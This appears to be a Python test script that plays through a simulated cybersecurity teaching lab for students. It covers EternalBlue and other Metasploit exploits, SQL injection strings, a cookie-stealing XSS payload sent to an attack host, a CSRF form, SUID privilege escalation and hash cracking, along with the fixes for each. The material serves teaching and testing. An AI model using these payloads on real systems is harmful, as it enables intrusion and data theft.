"""Plays every room from start to finish the way a student would, using only what the lab shows.

Run against a test server:  python tests/test_rooms.py http://127.0.0.1:1337 CLASS_CODE FACULTY_PASSWORD
It creates a student called Test Student. Remove it from the dashboard afterwards.
"""
import re
import sys
import uuid

import httpx

BASE, CODE, FPW = sys.argv[1:4]


class S:
    def __init__(self, name="Test Student", roll=None, code=None):
        self.c = httpx.Client(base_url=BASE, timeout=30, trust_env=False)
        self.roll = roll or "T" + uuid.uuid4().hex[:8].upper()
        stream = self.c.get("/api/site").json()["streams"][0]
        email = "t" + uuid.uuid4().hex[:10] + "@test.edu"
        r = self.c.post("/api/register", json={"code": code or CODE, "name": name, "roll": self.roll, "stream": stream, "email": email, "password": "testpass123"})
        assert r.status_code == 200, r.text

    def post(self, p, **d):
        import time
        for _ in range(20):
            r = self.c.post("/api" + p, json=d)
            if r.status_code != 429:
                break
            time.sleep(1)
        assert r.status_code == 200, f"{p} {d} {r.status_code} {r.text}"
        return r.json()

    def enter(self, rid):
        self.rid = rid
        self.m = self.post(f"/rooms/{rid}/start")
        return self.m

    def term(self, login=0):
        return self.post(f"/rooms/{self.rid}/term", login=login)["id"]

    def run(self, t, line):
        r = self.post(f"/rooms/{self.rid}/term/{t}", line=line)
        self.prompt = re.sub(r"\x1b\[\d*m", "", r["prompt"])
        return re.sub(r"\x1b\[\d*m", "", "".join(c[0] for c in r["chunks"]))

    def ans(self, q, v="", ok=True):
        r = self.post(f"/rooms/{self.rid}/answer", q=q, value=v)
        assert r["ok"] == ok, (q, v, r)
        return r["message"]

    def web(self, url, body=None):
        return self.post(f"/rooms/{self.rid}/browse", url=f"http://{self.m['ip']}{url}", method="POST" if body else "GET", body=body or "")


def has(text, *want):
    for w in want:
        assert w in text, f"{w!r} not in:\n{text}"
    return text


def flag(text):
    return re.search(r"FLAG\{[^}]+\}", text).group(0)


def blue():
    s = S(); m = s.enter("blue-harbour"); ip = m["ip"]; t = s.term()
    has(s.run(t, f"nmap {ip}"), "try -Pn")
    has(s.run(t, f"ping -c 4 {ip}"), "100% packet loss")
    o = has(s.run(t, f"nmap -Pn -sV --script vuln {ip}"), "445/tcp", "HARBOUR-PC", "ms17-010")
    s.ans("ports", str(len([p for p in re.findall(r"^(\d+)/tcp", o, re.M) if int(p) < 1000])))
    s.ans("host", re.search(r"Host: ([\w-]+)", o).group(1)); s.ans("bulletin", "MS17-010")
    s.ans("bulletin", "ms08-067", ok=False)
    has(s.run(t, "msfconsole"), "practice"); assert s.prompt == "msf6 > "
    has(s.run(t, "search ms17-010"), "0  exploit/windows/smb/ms17_010_eternalblue")
    s.run(t, "use 0"); has(s.run(t, "show options"), "RHOSTS", "172.17.")
    has(s.run(t, "run"), "failed to validate: RHOSTS")
    s.run(t, f"set RHOSTS {ip}")
    has(s.run(t, "exploit"), "no session was created", "LHOST")
    s.run(t, "set LHOST tun0")
    has(s.run(t, "run"), "WIN", "Meterpreter session 1 opened"); assert s.prompt.startswith("meterpreter")
    s.ans("module", "exploit/windows/smb/ms17_010_eternalblue"); s.ans("rhosts", "rhosts")
    s.ans("uid", re.search(r"username: (.+)", s.run(t, "getuid")).group(1))
    line = next(l for l in s.run(t, "hashdump").splitlines() if l.startswith("meera"))
    t2 = s.term(); s.run(t2, f"echo '{line}' > hash.txt")
    has(s.run(t2, "john hash.txt"), "--format=NT")
    o = s.run(t2, "john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt")
    s.ans("user", "meera"); s.ans("pw", re.search(r"^(\S+)\s+\(meera\)", o, re.M).group(1))
    files = re.findall(r"C:\\\S.*?\.txt", s.run(t, "search -f *.txt")); flags = {}
    for f in files:
        o = s.run(t, f'cat "{f}"')
        if "FLAG" in o: flags[f] = flag(o)
    assert len(flags) == 3, flags
    s.ans("flag1", next(v for k, v in flags.items() if "Harbour\\" in k)); s.ans("flag2", next(v for k, v in flags.items() if "config" in k))
    s.run(t, "shell"); s.run(t, "cd C:\\Users\\meera\\Documents"); has(s.run(t, "dir"), "passport.txt")
    s.ans("flag3", flag(s.run(t, "type passport.txt")))
    has(s.run(t, "systeminfo"), "KB976902"); s.run(t, "cd ..\\.."); assert s.prompt == "C:\\Users>", s.prompt
    s.run(t, "exit"); assert s.prompt.startswith("meterpreter"); s.run(t, "cd C:\\"); has(s.run(t, "ls"), "Harbour")
    has(s.run(t, "background"), "Backgrounding session 1"); has(s.run(t, "sessions"), "HARBOUR-PC"); s.run(t, "sessions -i 1"); assert s.prompt.startswith("meterpreter")
    s.run(t, "bg"); s.run(t, "set payload windows/x64/shell/reverse_tcp"); has(s.run(t, "run"), "Command shell session 2"); assert "system32>" in s.prompt
    has(s.run(t, "\x1a"), "Backgrounding session 2"); has(s.run(t, "sessions -u 2"), "session 3 opened"); s.run(t, "sessions 3"); has(s.run(t, "getuid"), "SYSTEM")
    has(s.run(t, "exit"), "Session 3 closed"); has(s.run(t, "sessions 3"), "Invalid session")
    s.run(t, "exit"); assert s.prompt.endswith("$ "); s.run(t, "exit"); assert s.prompt.endswith("$ ")
    s.ans("fix", "Install the MS17-010 security update"); s.ans("smb", "SMBv1"); s.ans("fw", "Block port 445 at the firewall")
    return s


def access():
    s = S(); s.enter("alice-bob"); a, b, c = s.term(0), s.term(1), s.term(2); P = "/srv/project/"
    s.ans("owner", s.run(a, f"ls -l {P}budget.csv").split()[2])
    s.ans("octal", s.run(a, f"stat -c %a {P}budget.csv").strip()); s.ans("denied", has(s.run(c, f"cat {P}budget.csv"), "Permission denied").strip())
    s.ans("diary", flag(s.run(b, "cat /home/alice/diary.txt")))
    s.ans("diaryfix", ok=False); has(s.run(b, "chmod 600 /home/alice/diary.txt"), "Operation not permitted")
    s.run(a, "chmod 000 diary.txt"); s.ans("diaryfix", ok=False); s.run(a, "chmod 600 diary.txt"); s.ans("diaryfix")
    has(s.run(b, "cat /home/alice/diary.txt"), "Permission denied")
    has(s.run(b, f"echo x >> {P}plan.txt"), "Permission denied"); s.ans("plan", ok=False); s.run(a, f"chmod 660 {P}plan.txt"); s.ans("plan")
    assert s.run(b, f"echo '3. Celebrate' >> {P}plan.txt") == ""; has(s.run(a, f"cat {P}plan.txt"), "Celebrate")
    has(s.run(b, f"chmod 777 {P}plan.txt"), "not permitted"); s.ans("whochmod", "It fails, because only the owner or root can change permissions")
    s.run(a, f"chmod 644 {P}budget.csv"); s.ans("budget", ok=False); s.run(a, f"chmod 640 {P}budget.csv")
    s.run(a, f"setfacl -m u:carol:r {P}budget.csv"); s.ans("budget"); has(s.run(c, f"cat {P}budget.csv"), "snacks"); has(s.run(c, f"echo x >> {P}budget.csv"), "denied")
    has(s.run(a, f"getfacl {P}budget.csv"), "user:carol:r--", "mask::r--")
    s.ans("plus", s.run(a, f"ls -l {P}budget.csv").split()[0][-1])
    s.run(a, f"chmod 600 {P}salary.csv"); s.ans("salary", ok=False); s.run(a, f"chmod 640 {P}salary.csv")
    s.run(a, f"setfacl -m u:bob:--- {P}salary.csv"); s.ans("salary"); has(s.run(b, f"cat {P}salary.csv"), "denied")
    s.run(a, f"setfacl -m m::r {P}plan.txt"); has(s.run(a, f"getfacl {P}plan.txt"), "group::rw-\t\t\t#effective:r--"); s.ans("effective", "effective")
    has(s.run(b, f"echo x >> {P}plan.txt"), "denied")
    s.run(a, f"setfacl -d -m u:carol:r {P}reports"); s.ans("default", ok=False); s.run(a, f"echo 'week 1' > {P}reports/week1.txt"); s.ans("default", ok=False)
    has(s.run(c, f"cat {P}reports/week1.txt"), "denied"); s.run(a, f"setfacl -m u:carol:rx {P}reports"); s.ans("default"); has(s.run(c, f"cat {P}reports/week1.txt"), "week 1")
    rw, r, n = "read and write", "read", "none"
    grid = [[rw, n, r], [n, r, r], [r, rw, rw]]
    good = {f"{i},{j}": v for i, row in enumerate(grid) for j, v in enumerate(row)}
    s.ans("matrix", {**good, "0,1": r}, ok=False); s.ans("matrix", good)
    s.ans("dac", "Discretionary access control (DAC)"); s.ans("rbac", "Role-based access control (RBAC)")
    assert s.web("/payslip?id=2040")["url"].endswith("/")
    r = s.web("/", "username=bob&password=bob123"); has(r["html"], "payslip?id=2041")
    s.ans("alicepay", re.search(r"Rs (\d+)", s.web("/payslip?id=2040")["html"]).group(1)); s.ans("director", flag(s.web("/payslip?id=2001")["html"]))
    s.ans("idorfix", "Check on the server that the payslip belongs to the logged-in person")
    s.run(a, "su bob"); s.run(a, "wrong"); assert s.run(a, "whoami") == "alice\n"; s.run(a, "su bob"); s.run(a, "bob123"); assert s.run(a, "whoami") == "bob\n"
    return s


def sqli():
    from urllib.parse import quote as q
    s = S(); s.enter("paperback-lane"); t = s.term()
    find = lambda x: s.web("/?q=" + q(x))["html"]
    stock = lambda x: "<b>In stock" in s.web("/stock?id=" + q(x))["html"]
    login = lambda u: s.web("/login", f"username={q(u)}&password=x")
    has(find("Godan"), "Premchand"); s.ans("engine", re.search(r"(\w+) error:", find("'")).group(1)); has(find("' OR 1=1--"), "The Monsoon Ledger"); s.ans("hidden", "The Monsoon Ledger")
    has(login("admin")["html"], "Wrong username")
    s.ans("first", re.search(r"Logged in as <b>(\w+)", login("' OR 1=1--")["html"]).group(1)); s.ans("admin", flag(login("admin'--")["html"]))
    n = next(k for k in range(1, 9) if "SQLite error" in find(f"' ORDER BY {k}--")) - 1; s.ans("cols", str(n))
    has(find("' UNION SELECT 1, name, sql, 4 FROM sqlite_master--"), "back_office"); s.ans("table", "back_office")
    s.ans("union", flag(find("' UNION SELECT id, note, 1, 1 FROM back_office--")))
    h = re.search(r"librarian</td><td>([0-9a-f]{32})", find("' UNION SELECT id, username, password, role FROM users--")).group(1)
    s.run(t, f"echo 'librarian:{h}' > hash.txt"); o = s.run(t, "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt")
    pw = re.search(r"^(\S+)\s+\(librarian\)", o, re.M).group(1); s.ans("libpw", pw); s.ans("md5", "A slow, salted hash such as bcrypt or Argon2")
    has(s.web("/login", f"username=librarian&password={pw}")["html"], "staff")
    assert stock("1 AND 1=1") and not stock("1 AND 1=2") and stock("1") and not stock("5")
    sub = "1 AND (SELECT {} FROM settings WHERE name='safe_pin'){}"
    s.ans("len", str(next(k for k in range(1, 9) if stock(sub.format("length(value)", f"={k}")))))
    pin = "".join(next(d for d in "0123456789" if stock(sub.format(f"substr(value,{k},1)", f"='{d}'"))) for k in (1, 2, 3, 4)); s.ans("pin", pin)
    for evil in ("'; DROP TABLE books--", "' UNION SELECT 1,2,3,load_extension('x')--", "' UNION SELECT 1,2,3,randomblob(100000000)--",
                 "' UNION WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c) SELECT x,1,1,1 FROM c--"):
        find(evil)  # must return quickly and change nothing
    has(find("Godan"), "Premchand")
    A, B, C = ("Delete the words OR, UNION and -- from whatever the user types", "Hide the database errors and the SQL from visitors", "Send the SQL and the user's text separately, using ? placeholders")
    has(s.ans("fix", A, ok=False), "admin", "unreleased", "back_office", "pin"); has(s.ans("fix", B, ok=False), "admin", "pin")
    s.ans("fix", C); assert "Monsoon" not in find("' OR 1=1--"); has(find("Godan"), "Premchand", "?"); has(login("admin'--")["html"], "Wrong username")
    s.ans("why", "The database treats the user's text only as a value, never as SQL")
    has(s.run(t, f"curl -i http://{s.m['ip']}/?q=godan"), "200 OK", "Premchand")
    return s


def privesc():
    s = S(); s.enter("cargo-depot"); t = s.term(0)
    assert s.run(t, "whoami").strip() == "www-data"
    has(s.run(t, "id"), "uid=33(www-data)")
    s.ans("who", "www-data"); s.ans("userflag", flag(s.run(t, "cat /var/www/user.txt"))); s.ans("home", s.run(t, "pwd").strip())
    has(s.run(t, "sudo -l"), "not in the sudoers file"); s.ans("sudo", "It is not in the sudoers file")
    has(s.run(t, "find / -perm -4000 -type f 2>/dev/null"), "/usr/bin/find", "/usr/bin/passwd")
    s.ans("suid", "find"); s.ans("whybit", "It runs with root's powers even when you start it")
    s.run(t, "find /var/www/user.txt -exec /bin/sh ;"); assert s.prompt.endswith("# "), s.prompt
    assert s.run(t, "whoami").strip() == "root"
    s.ans("rootwhoami", "root"); s.ans("rootflag", flag(s.run(t, "cat /root/root.txt"))); s.ans("gtfobins", "gtfobins")
    s.run(t, "exit"); assert s.prompt.endswith("$ ")
    has(s.run(t, "cat /root/root.txt"), "Permission denied")
    import re as _re
    pw = _re.search(r"root password on this box is (\S+)", s.run(t, "cat /home/neha/handover.txt")).group(1)
    s.ans("rootpw", pw); s.ans("whichfile", "/home/neha/handover.txt"); s.ans("reuse", "Password reuse")
    s.run(t, "su root"); s.run(t, pw); assert s.run(t, "whoami").strip() == "root"
    s.run(t, "exit"); s.run(t, "su root"); has(s.run(t, "nope"), "Authentication failure")
    s.ans("fixsuid", "chmod u-s /usr/bin/find"); s.ans("fixpw", "Change it, stop reusing it, and remove it from the file"); s.ans("principle", "least privilege")
    return s


def shelftalk():
    from urllib.parse import quote as Q
    s = S(); m = s.enter("shelftalk"); IP, ATT = m["ip"], m["attack_ip"]
    def browse(url, body=None):
        return s.post(f"/rooms/{s.rid}/browse", url=url, method="POST" if body is not None else "GET", body=body or "")
    # Task 1: reflected XSS
    has(s.ans("reflected", "<script>alert(1)</script>"), "runs in the")
    s.post(f"/rooms/{s.rid}/answer", q="reflected", value="just text")  # a wrong try is fine
    s.ans("rvss", "The script is sent to the server and immediately bounced back into the page")
    # Task 2: stored XSS -> steal cookie via the browser + logger
    payload = f'<script>new Image().src="http://{ATT}/steal?c="+document.cookie</script>'
    browse(f"http://{IP}/", f"author=attacker&review={Q(payload)}")
    log = browse(f"http://{ATT}/")["html"]
    stolen = re.search(r"st_session=(FLAG\{[^}]+\})", log).group(1)
    s.ans("stolen", stolen); s.ans("httponly", "HttpOnly")
    # Task 3: CSRF
    poc = f'<form action="http://{IP}/account/email" method="post"><input name="email" value="attacker@evil.com"></form><script>document.forms[0].submit()</script>'
    msg = s.ans("csrf", poc); has(msg, "silently became")
    s.ans("hijack", re.search(r"FLAG\{[^}]+\}", msg).group(0))
    s.ans("csrfwhy", "The browser attaches the moderator's cookies to any request to that site")
    # Task 4: defence
    A_X = ("Escape every piece of user input before putting it into the page", "Ask visitors not to use < and > in reviews", "Load the reviews more slowly")
    A_C = ("Add a secret token to the form and check it on the server for every change", "Only accept the change if the email field is not empty", "Use a GET request instead of POST for the change")
    s.ans("fixx", A_X[1], ok=False); s.ans("fixx", A_X[0])
    s.ans("fixc", A_C[2], ok=False); s.ans("fixc", A_C[0])
    s.ans("defence", "output encoding")
    # after encode, the stored payload is now inert: re-post and confirm nothing new is logged
    before = browse(f"http://{ATT}/")["html"].count("st_session=")
    browse(f"http://{IP}/", f"author=x&review={Q(payload)}")
    after = browse(f"http://{ATT}/")["html"].count("st_session=")
    assert after == before, "payload still fired after the encode fix"
    return s


def depotcart():
    s = S(); m = s.enter("depotcart"); IP = m["ip"]
    s.ans("field", "price"); s.ans("where", "A hidden field inside the page, which the browser sent back")
    raw = "POST /checkout HTTP/1.1\nHost: depotcart\nContent-Type: application/x-www-form-urlencoded\n\nitem=drone&price=1&qty=1"
    msg = s.ans("tamper", raw); has(msg, "charged you less")
    s.ans("receipt", flag(msg))
    msg2 = s.ans("promote", "role=admin&name=Reader"); has(msg2, "Admin code")
    s.ans("admincode", flag(msg2))
    P = ("Look up the price on the server from the item name, and ignore the price the browser sends", "Mark the price field read-only in the form")
    A = ("Decide the role on the server from the logged-in account, never from a form field", "Rename the role field to something hard to guess")
    s.ans("fixp", P[1], ok=False); s.ans("fixp", P[0])
    s.ans("fixa", A[1], ok=False); s.ans("fixa", A[0])
    s.ans("rule", "client")
    return s


def strongroom():
    s = S(); s.enter("strongroom"); t = s.term(0)
    s.run(t, "cd strongroom")
    h = s.run(t, "sha256sum firmware.bin").split()[0]
    assert len(h) == 64, h
    s.ans("hash", h)
    assert s.run(t, "sha256sum firmware-mirror.bin").split()[0] != h
    s.ans("match", "No, so the mirror has been changed and should not be trusted"); s.ans("oneway", "Hashing is one-way; it throws information away")
    import re as _re
    pw = _re.search(r"Password: (\S+)", s.run(t, "cat vault-readme.txt")).group(1)
    s.ans("vaultpw", pw)
    s.ans("vaultflag", flag(s.run(t, f"openssl enc -aes-256-cbc -d -in vault.enc -k {pw}")))
    has(s.run(t, "openssl enc -aes-256-cbc -d -in vault.enc -k wrongpass"), "bad decrypt"); s.ans("wrongpw", "bad decrypt")
    jc = s.run(t, "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt leaked.hash")
    s.ans("cracked", _re.search(r"^(\S+)\s+\(victim\)", jc, _re.M).group(1)); s.ans("slow", "bcrypt")
    has(s.run(t, "openssl dgst -sha256 -verify depot-pub.pem -signature contract.sig contract.txt"), "Verified OK")
    has(s.run(t, "openssl dgst -sha256 -verify depot-pub.pem -signature contract.sig contract-forged.txt"), "Verification Failure")
    s.ans("genuine", "contract.txt"); s.ans("forged", "Verification Failure"); s.ans("proves", "The file is unchanged, and it came from the holder of the private key")
    return s


def ice():
    s = S(); m = s.enter("ice-station"); ip, att = m["ip"], m["attack_ip"]; t = s.term(0)
    has(s.run(t, f"nmap -sV {ip}"), "Icecast", "8000")
    s.ans("port", "8000"); s.ans("service", "icecast")
    s.run(t, "msfconsole"); has(s.run(t, "search icecast"), "icecast_header")
    s.run(t, "use exploit/windows/http/icecast_header"); s.run(t, f"set RHOSTS {ip}")
    has(s.run(t, "run"), "LHOST")  # LHOST still the eth0 default -> fails
    s.run(t, "set LHOST tun0"); has(s.run(t, "run"), "session", "opened"); assert "system32>" in s.prompt, s.prompt
    s.ans("module", "exploit/windows/http/icecast_header"); s.ans("eternalblue", "No, this box is not vulnerable to it; you must match the exploit to the service")
    assert "system" in s.run(t, "whoami").lower()
    s.run(t, "cd C:\\Users\\dj\\Desktop"); s.ans("userflag", flag(s.run(t, "type user.txt")))
    s.ans("rootflag", flag(s.run(t, "type C:\\Users\\Administrator\\Desktop\\root.txt")))
    s.ans("fix", "Update Icecast to a current, patched version"); s.ans("expose", "Only expose services that must be public, and firewall the rest")
    return s


def kioptrix():
    s = S(); m = s.enter("kioptrix"); ip = m["ip"]; t = s.term(0)
    has(s.run(t, f"nmap -sV {ip}"), "Samba", "139")
    s.ans("sambaport", "139"); s.ans("old", "It points to the exact known exploit that works against it")
    s.run(t, "msfconsole"); has(s.run(t, "search usermap_script"), "usermap_script")
    s.run(t, "use exploit/multi/samba/usermap_script"); s.run(t, f"set RHOSTS {ip}"); s.run(t, "set LHOST tun0")
    has(s.run(t, "run"), "session", "opened"); assert s.prompt.endswith("# "), s.prompt
    s.ans("module", "exploit/multi/samba/usermap_script")
    has(s.run(t, "id"), "uid=0(root)"); s.ans("whoami", "root")
    s.ans("userflag", flag(s.run(t, "cat /home/harold/user.txt"))); s.ans("rootflag", flag(s.run(t, "cat /root/root.txt")))
    s.ans("fix", "Update Samba to a supported version, and remove it if it is not needed"); s.ans("surface", "attack surface")
    return s


def incident():
    import re as _re
    s = S(); s.enter("the-incident"); t = s.term(0); s.run(t, "cd case")
    dom = _re.search(r"support@(\S+?)>", s.run(t, "cat suspicious.eml")).group(1)
    s.ans("sender", dom); s.ans("mismatch", "A disguised or spoofed link"); s.ans("action", "Not click anything and report it to IT")
    hsh = s.run(t, "sha256sum downloads/invoice_scan.pdf.exe").split()[0]
    has(s.run(t, f"grep {hsh} threat-intel.csv"), "malicious", "DepotLocker")
    s.ans("verdict", "Yes, its hash is on the known-bad list"); s.ans("family", "DepotLocker")
    s.ans("doubleext", "The real extension is .exe, so it is a program disguised as a PDF")
    fails = s.run(t, 'grep "Failed password" auth.log | wc -l').strip()
    acc = s.run(t, 'grep "Accepted password" auth.log')
    s.ans("attackerip", _re.search(r"from (\S+) port", acc).group(1)); s.ans("fails", fails)
    s.ans("account", _re.search(r"Accepted password for (\S+) from", acc).group(1)); s.ans("brute", "brute force")
    note = s.run(t, "cat fileshare/README_RESTORE_FILES.txt")
    s.ans("note", "README_RESTORE_FILES.txt"); s.ans("campaign", flag(note))
    s.ans("pay", "No; paying funds crime and does not guarantee recovery. Restore from backups")
    s.ans("prevent", "Staff training, multi-factor authentication, patching, and offline backups")
    return s


def finish(s, rid):
    import time
    while (got := s.c.get("/api/me")).status_code == 429: time.sleep(1)
    me = got.json(); r = next(r for r in me["rooms"] if r["id"] == rid); n = sum(map(len, r["tasks_q"]))
    assert len(r["solved"]) == n, (rid, set(sum(r["tasks_q"], [])) - set(r["solved"])); print(f"{rid}: all {n} questions solved")


if __name__ == "__main__":
    done = [(blue(), "blue-harbour"), (access(), "alice-bob"), (sqli(), "paperback-lane"), (privesc(), "cargo-depot"), (shelftalk(), "shelftalk"), (depotcart(), "depotcart"), (strongroom(), "strongroom"), (ice(), "ice-station"), (kioptrix(), "kioptrix"), (incident(), "the-incident")]
    for s, rid in done: finish(s, rid)
    f = httpx.Client(base_url=BASE, trust_env=False); assert f.get("/api/faculty/overview").status_code == 401
    assert f.post("/api/faculty/login", json={"password": "nope"}).status_code == 403
    assert f.post("/api/faculty/login", json={"password": FPW}).status_code == 200
    cid = f.get("/api/faculty/overview").json()["classes"][0]["id"]
    rows = {x["roll"]: x for x in f.get(f"/api/faculty/board?klass={cid}").json()["students"]}
    for s, rid in done: assert rows[s.roll]["rooms"][rid]["done"], (s.roll, rid)
    assert done[0][0].roll in f.get(f"/api/faculty/progress.csv?klass={cid}").text; print("faculty dashboard shows all rooms finished")
    for s, _ in done: f.delete(f"/api/faculty/accounts/{rows[s.roll]['id']}")
